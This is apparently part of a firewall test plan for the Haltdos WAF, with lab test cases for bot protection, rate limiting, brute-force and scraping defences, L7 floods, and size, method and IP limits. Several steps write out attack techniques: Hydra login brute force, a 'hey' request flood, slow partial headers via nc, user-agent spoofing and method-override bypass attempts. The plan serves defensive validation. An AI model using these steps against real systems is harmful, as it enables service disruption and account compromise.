
**Test Procedure:**

1. Create `/old` -> `/new` with 301; test `curl -sI`.
2. Repeat with 302, 307, 308.
3. Add a condition (e.g. header) and confirm conditional redirection.
4. Test query-string preservation.

**Expected Result:**
Status and Location are as configured; unrelated URIs unaffected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-069: Upstream (routing) rule

**Test Case ID:** WAF-069

**Feature:** Upstream (routing) rule

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/servergroup/

**Objective:** Verify requests are routed to a server group by condition.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Two server groups (web, api) with distinguishable responses.

**Test Procedure:**

1. Create Upstream Rule: URL contains `/API` -> api group.
2. Request `/API/x` and `/x`.
3. Verify which group served each (origin logs).

**Expected Result:**
Conditional routing works; default group serves the rest.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.4 Bot Protection and Anti-Automation (Area D)

Bot Protection profile settings (crawlers, rate/burst, Tor, anonymous proxy, bad reputation, Advance Bot Protection) and the listener Advance Settings (fingerprint, token, challenge thresholds).

#### WAF-070: Crawler lists: allowed, bad, suspicious

**Test Case ID:** WAF-070

**Feature:** Crawler lists: allowed, bad, suspicious

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/bot

**Objective:** Verify user-agent lists in Bot Protection.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Allowed Crawlers `googlebot`; Bad Crawlers `evilbot`; Suspicious Crawlers `slowbot`.

**Test Procedure:**

1. `curl -A "Googlebot/2.1" ...` -> expect pass.
2. `curl -A "evilbot" ...` -> expect drop.
3. Send 60 requests quickly with `-A slowbot`.
4. Check that a fake Googlebot UA from a non-Google IP is handled (spoofing observation).

**Expected Result:**
Allowed passes; bad is dropped; suspicious is rate-limited via bot rate/burst. UA spoofing exposure is recorded (docs list UA-based matching only).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-071: Bot request rate, burst and track duration

**Test Case ID:** WAF-071

**Feature:** Bot request rate, burst and track duration

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/bot

**Objective:** Verify Maximum Bot Request Rate / Burst / Track Duration. Defaults conflict across versions (20/30 vs 30/50): record the installed defaults.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Rate 5, Burst 8, Track Duration 30; Burst >= Rate.

**Test Procedure:**

1. Send 4 req/s with a suspicious UA for 20 s (pass).
2. Send 20 requests at once.
3. Wait Track Duration and retry.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Over-rate requests are dropped; window resets after Track Duration.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-072: Tor traffic handling

**Test Case ID:** WAF-072

**Feature:** Tor traffic handling

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/bot

**Objective:** Verify action options for Tor exit-node traffic.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Authorized lab; Tor client (torsocks/Tor Browser) available.

**Test Procedure:**

1. Set Tor Traffic = NO ACTION; request through Tor; confirm pass.
2. Set DROP; request through Tor.
3. Set SEND CAPTCHA / SEND CRYPTO CHALLENGE and observe the page.
4. Send a normal request from a non-Tor IP.

**Expected Result:**
Action applies only to Tor sources; non-Tor unaffected. If Tor intel list is stale, note it.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-073: Anonymous proxy traffic

**Test Case ID:** WAF-073

**Feature:** Anonymous proxy traffic

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/bot

**Objective:** Verify anonymous proxy action.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. A known anonymous proxy/VPN exit IP.

**Test Procedure:**

1. Set Anonymous Proxy Traffic = DROP; request through the proxy.
2. Test SEND CAPTCHA.

**Expected Result:**
Proxy traffic is mitigated; direct traffic is not.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-074: Bad reputation traffic (Threat Stream)

**Test Case ID:** WAF-074

**Feature:** Bad reputation traffic (Threat Stream)

**Edition:** NOT STATED; Threat Stream intel

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/bot

**Objective:** Verify action for IPs reported by Haltdos Threat Stream.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Intel updated; a test IP present in the feed (or a custom intel feed entry).

**Test Procedure:**

1. Set Bad Reputation Traffic = DROP.
2. Request from the listed IP.
3. Request from a clean IP.
4. Set SEND CAPTCHA and repeat.

**Expected Result:**
Listed IP mitigated; clean IP passes. Record feed freshness.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-075: Advanced bot protection: FINGERPRINT

**Test Case ID:** WAF-075

**Feature:** Advanced bot protection: FINGERPRINT

**Edition:** E (Device Fingerprinting advanced); Community/Pro basic

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/advance-settings/

**Objective:** Verify fingerprint-based human vs bot decision.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Advance Bot Protection = FINGERPRINT; Fingerprint settings (Allow Rooted Devices/Emulator = Disable).

**Test Procedure:**

1. Load the site in a real browser; navigate normally.
2. Request the same pages with curl and a headless browser (Playwright).
3. Compare actions (Drop/Challenge/Record/Rate Limit).
4. Toggle Allow Emulator and test with an emulator/mobile profile.

**Expected Result:**
Real browsers pass; scripted clients are challenged/mitigated per Fingerprint action.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-076: Token validation (X-Bot-Token)

**Test Case ID:** WAF-076

**Feature:** Token validation (X-Bot-Token)

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/advance-settings/

**Objective:** Verify API requests need a valid token (Token Name default X-Bot-Token, Token Request URI /__verify/token/).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Advance Bot Protection = TOKEN VALIDATION; Bot Token Location = HEADER.

**Test Procedure:**

1. Call the API without a token.
2. Obtain a token from `/__verify/token/` (per docs) and call with it.
3. Call with a tampered token.
4. Call after token rotation (Token Rotation Duration) or error margin (60 s).

**Expected Result:**
No/invalid/expired token is mitigated; valid token passes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-077: Human verification challenge types

**Test Case ID:** WAF-077

**Feature:** Human verification challenge types

**Edition:** Captcha: P+E; Crypto: E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Verify Human Verification Challenge options on new sessions: JS challenge (with loading / with message), Cryptographic Challenge, CAPTCHA.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Settings > Human Verification Challenge (v9).

**Test Procedure:**

1. Set each option in turn; open the site with a clean browser profile.
2. Solve and confirm access; check the session cookie.
3. Request with curl (no JS) and note the behaviour.
4. Check CAPTCHA Validation Expiry (default 86400 s) by reducing it in lab.

**Expected Result:**
Challenge appears for new sessions; solved sessions pass until expiry; non-JS clients do not pass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-078: Challenge thresholds and difficulty

**Test Case ID:** WAF-078

**Feature:** Challenge thresholds and difficulty

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/advance-settings/

**Objective:** Verify Captcha/Crypto Failed and Unanswered thresholds (default 3) and Crypto difficulty (1-9).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Fail the CAPTCHA 3 times; observe the follow-up action.
2. Ignore the challenge 3 times.
3. Raise Crypto Challenge difficulty and measure browser solve time.

**Expected Result:**
Exceeding thresholds triggers escalation (block/blacklist); difficulty increases solve time.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-079: Automated scraping protection (KB 1035)

**Test Case ID:** WAF-079

**Feature:** Automated scraping protection (KB 1035)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1035

**Objective:** Verify mitigation of recon/scraping behaviour.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Bot Protection + Rate Limit Rule on listing pages.

**Test Procedure:**

1. Scrape 500 pages with `wget -r` or a Python script at full speed.
2. Repeat at human speed.
3. Repeat with rotating User-Agent.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
High-speed scraping is limited; human-speed browsing passes. UA rotation behaviour documented.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-080: Brute-force protection on login (KB 1013)

**Test Case ID:** WAF-080

**Feature:** Brute-force protection on login (KB 1013)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1013

**Objective:** Verify login brute force is throttled/challenged.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Rate Limit Rule on POST /login with challenge/blacklist action; use test accounts only.

**Test Procedure:**

1. Send 5 wrong passwords at normal pace (pass).
2. Send 50 attempts quickly via Burp Intruder/Hydra (lab).
3. Confirm later valid logins are impacted only for the offending IP/session.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Attempts above threshold are challenged/blocked and logged; legitimate users from other IPs unaffected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-081: TLS fingerprinting (JA3 / JA4)

**Test Case ID:** WAF-081

**Feature:** TLS fingerprinting (JA3 / JA4)

**Edition:** NOT STATED (mentioned in v9 WAF overview)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf

**Objective:** Document the available JA3/JA4 controls.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Check UI for any JA3/JA4 option; configuration steps are NOT STATED.

**Test Procedure:**

1. Search the UI (rules, conditions, bot settings) for JA3/JA4 fields.
2. If available, create a rule on a known client fingerprint (curl vs browser) and test.
3. If not available, mark Not Applicable and record the UI path searched.

**Expected Result:**
Either a working fingerprint-based control or documented absence.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-082: Mobile app protection (Anti-BOT Mobile SDK)

**Test Case ID:** WAF-082

**Feature:** Mobile app protection (Anti-BOT Mobile SDK)

**Edition:** E (comparison table)

**Documentation Reference:** https://docs.haltdos.com/professional/comparison/

**Objective:** Verify SDK-based token flow for mobile apps.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Sample app integrated with the Haltdos mobile SDK (separate licensing/integration).

**Test Procedure:**

1. Call the API from the SDK-enabled app.
2. Call the same API with curl/Postman.
3. Test from a rooted device/emulator.

**Expected Result:**
SDK client passes; non-SDK client is challenged/blocked. Mark Not Applicable if the SDK is not licensed.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.5 DDoS and Traffic Protection (Area E)

All load generation must be small, controlled and pre-approved. Volumetric (L3/L4) DDoS is out of scope for this document.

#### WAF-083: Layer 7 flood: controlled rate-limit validation

**Test Case ID:** WAF-083

**Feature:** Layer 7 flood: controlled rate-limit validation

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/ratelimit_rules

**Objective:** Verify L7 request-flood mitigation using a small, controlled load. NOT a stress test.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Written approval; test host isolated; Rate Limit Rule (rate 10, burst 20) on `/`; max 500 requests total; monitor origin CPU.

**Test Procedure:**

1. Baseline: 5 req/s for 30 s; record latency.
2. Flood: `hey -n 500 -c 20 https://<WAF>/` (or `ab -n 500 -c 20`).
3. Count status codes and drops; watch origin hits.
4. Stop; wait for the rule window; resend baseline.

**Expected Result:**
Excess traffic is dropped at the WAF; origin request count is far below 500; service recovers immediately after the window. Volumetric (L3/L4) DDoS is out of scope here.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-084: Connection handling: limits, keep-alive, timeouts

**Test Case ID:** WAF-084

**Feature:** Connection handling: limits, keep-alive, timeouts

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify connection-related settings: Limit MAX Collection, Max Requests per Connection (default 1000), Client Keep-Alive, Client Header/Body Timeout (default 300 s).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lower values in lab (e.g. header timeout 10 s, Max Requests 20).

**Test Procedure:**

1. Open a connection and send a partial header slowly (`nc`/openssl) and wait for timeout.
2. Send 25 requests on one keep-alive connection (`curl --next` or `ab -k`) and note the closure at 20.
3. Open connections above the configured limit (small count) and observe refusals.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Slow/idle clients are closed at timeouts; per-connection request cap enforced; no origin impact.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-085: Profile IP blacklist / whitelist prefixes

**Test Case ID:** WAF-085

**Feature:** Profile IP blacklist / whitelist prefixes

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/geo_filtering

**Objective:** Verify Blacklist IP Prefixes and Whitelist IP Prefixes (IPv4 CIDR and IPv6).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Two test client IPs.

**Test Procedure:**

1. Blacklist client A prefix; request from A (dropped) and B (pass).
2. Whitelist A while also blacklisted; record which wins (precedence NOT STATED).
3. Add IPv6 prefix and repeat from an IPv6 client.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Blacklisted traffic is dropped; whitelist behaves as documented; precedence recorded.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-086: Geo-fencing by country

**Test Case ID:** WAF-086

**Feature:** Geo-fencing by country

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/geo_filtering

**Objective:** Verify Blacklist Countries (ISO 3166-1 alpha-2) and whitelisted-IP exceptions.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Test sources from at least two countries (or lab geo-IP override).

**Test Procedure:**

1. Blacklist a country; request from it (dropped) and from another (pass).
2. Add the source IP to Whitelist IP Prefixes and retry.
3. Use the 'Not Country' option mentioned in docs (e.g. Not IN) if present.
4. Check geolocation accuracy for a VPN IP (docs warn geo can be masked).

**Expected Result:**
Country-based block works; whitelisted IP bypasses; limitations recorded.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-087: Temporary blacklist duration and tarpit

**Test Case ID:** WAF-087

**Feature:** Temporary blacklist duration and tarpit

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1022

**Objective:** Verify Temporary Blacklist Duration and Tarpit actions.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Temporary Blacklist Duration = 60 s; rule with action Temporary Blacklist Src IP.

**Test Procedure:**

1. Trigger the rule from one IP.
2. Request any URL from that IP (blocked).
3. Wait 60 s; request again (allowed).
4. Repeat with Tarpit; measure response delay.

**Expected Result:**
Blocked for the configured duration only; tarpit slows the connection. Duration 0 keeps the default (no suspension).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-088: Maximum HTTP body size (KB 1042)

**Test Case ID:** WAF-088

**Feature:** Maximum HTTP body size (KB 1042)

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify Maximum HTTP Body Size (default 10485760 bytes) drops oversize requests.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Set to 102400 bytes in lab.

**Test Procedure:**

1. POST a 50 KB body (pass).
2. POST a 200 KB body (`head -c 200000 /dev/zero | curl -ski --data-binary @- ...`).
3. Test chunked transfer with the same size.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Oversize requests are rejected before reaching the origin; chunked variant too.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-089: Header size and count limits

**Test Case ID:** WAF-089

**Feature:** Header size and count limits

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify Maximum HTTP Header Size (default 4096 B), Max Header Fields (default 30), field name (50) and value (2048) lengths.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send a 5 KB cookie.
2. Send 40 small headers.
3. Send a header name of 60 chars and a value of 3000 chars.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Each over-limit request is dropped; normal requests pass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-090: Allowed HTTP methods

**Test Case ID:** WAF-090

**Feature:** Allowed HTTP methods

**Edition:** NOT STATED per edition

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify methods outside the allowed list are dropped (default list in docs includes GET/PUT/POST/DELETE/HEAD/OPTIONS).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send GET/POST/HEAD/OPTIONS (pass).
2. Send TRACE, CONNECT, PATCH, PROPFIND, and a random method `FOO`.
3. Restrict methods to GET/POST and retest DELETE/PUT.
4. Test X-HTTP-Method-Override: DELETE on a POST.

**Expected Result:**
Disallowed methods are dropped; override header does not bypass (or is recorded as a gap).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-091: IPv6 handling (KB 1014)

**Test Case ID:** WAF-091

**Feature:** IPv6 handling (KB 1014)

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1014

**Objective:** Verify IPv6 on the listener (Enable IPv6 default Enable).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. IPv6 enabled on the interface and virtual IP; AAAA DNS record.

**Test Procedure:**

1. `curl -6 -ski https://<WAF>/`.
2. Send SQLi probe over IPv6.
3. Check the IPv6 source in Incidents.
4. Blacklist an IPv6 prefix and retest.

**Expected Result:**
IPv6 traffic is proxied and inspected like IPv4; events show IPv6 sources.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-092: Threat intelligence feed blacklist (Settings > Blacklist)

**Test Case ID:** WAF-092

**Feature:** Threat intelligence feed blacklist (Settings > Blacklist)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/Settings/blacklist

**Objective:** Verify Threat Intel Feed entries are blocked.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Feed with a test IP (or custom feed under Platform > Integrations > Threat Intel for Enterprise).

**Test Procedure:**

1. Add the feed; wait for sync.
2. Request from the listed IP (dropped) and from another IP (pass).
3. Remove the feed and retest.
4. Check ingestion errors in Events.

**Expected Result:**
Listed IPs are dropped. Custom third-party intel is Enterprise only.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-093: Global IP whitelist / blacklist

**Test Case ID:** WAF-093

**Feature:** Global IP whitelist / blacklist

**Edition:** E (comparison table)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/Settings/blacklist

**Objective:** Verify global lists apply across listeners.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Add an IP to the global blacklist.
2. Request from it on two listeners.
3. Remove it and retest.

**Expected Result:**
Blocked on all listeners until removed.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-094: Malicious source protection (edition tiers)

**Test Case ID:** WAF-094

**Feature:** Malicious source protection (edition tiers)

**Edition:** Basic C / Comprehensive P / Advanced E

**Documentation Reference:** https://docs.haltdos.com/professional/comparison/

**Objective:** Observe behaviour of Malicious Source Protection per edition; docs do not describe the mechanism.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Record the edition tier from the Comparison page.
2. Generate repeated violations (3 distinct attack types) from one IP.
3. Check whether the source is auto-blacklisted and for how long.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Repeat offenders are throttled/blocked per tier. Record the observable logic (NOT STATED).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-095: Traffic anomaly: learning Error Rate / Drop Rate

**Test Case ID:** WAF-095

**Feature:** Traffic anomaly: learning Error Rate / Drop Rate

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/learning

**Objective:** Verify Error Rate and Drop Rate thresholds blacklist sources temporarily.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Learning Mode LEARN & MITIGATE; Error Rate = 5; Drop Rate = 5 (v7 page).

**Test Procedure:**

1. Generate normal traffic (pass).
2. Generate 10 requests that cause backend 404/500.
3. Check if the source is temporarily blacklisted (minutes).
4. Check Trigger Threshold (default 100000) semantics.

**Expected Result:**
Source exceeding error/drop rate is temporarily blacklisted. Defaults/semantics partly NOT STATED.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-096: Dedicated DDoS module (separate docs)

**Test Case ID:** WAF-096

**Feature:** Dedicated DDoS module (separate docs)

**Edition:** E / separate product

**Documentation Reference:** https://docs.haltdos.com/enterprise/ddos/

**Objective:** Confirm whether the DDoS product (profiles, geo filtering, bot protection, metrics) is licensed and test only its in-scope features.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Separate license; scrubbing/volumetric tests are OUT OF SCOPE.

**Test Procedure:**

1. Check the licence/UI for the DDoS app.
2. Create a DDoS profile with a low rate threshold and send a controlled burst.
3. Review Network Incidents and Metrics.
4. Mark Not Applicable if not licensed.

**Expected Result:**
Applicable only with the DDoS module; otherwise Not Applicable.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.6 API and Web Service Protection (Area F)

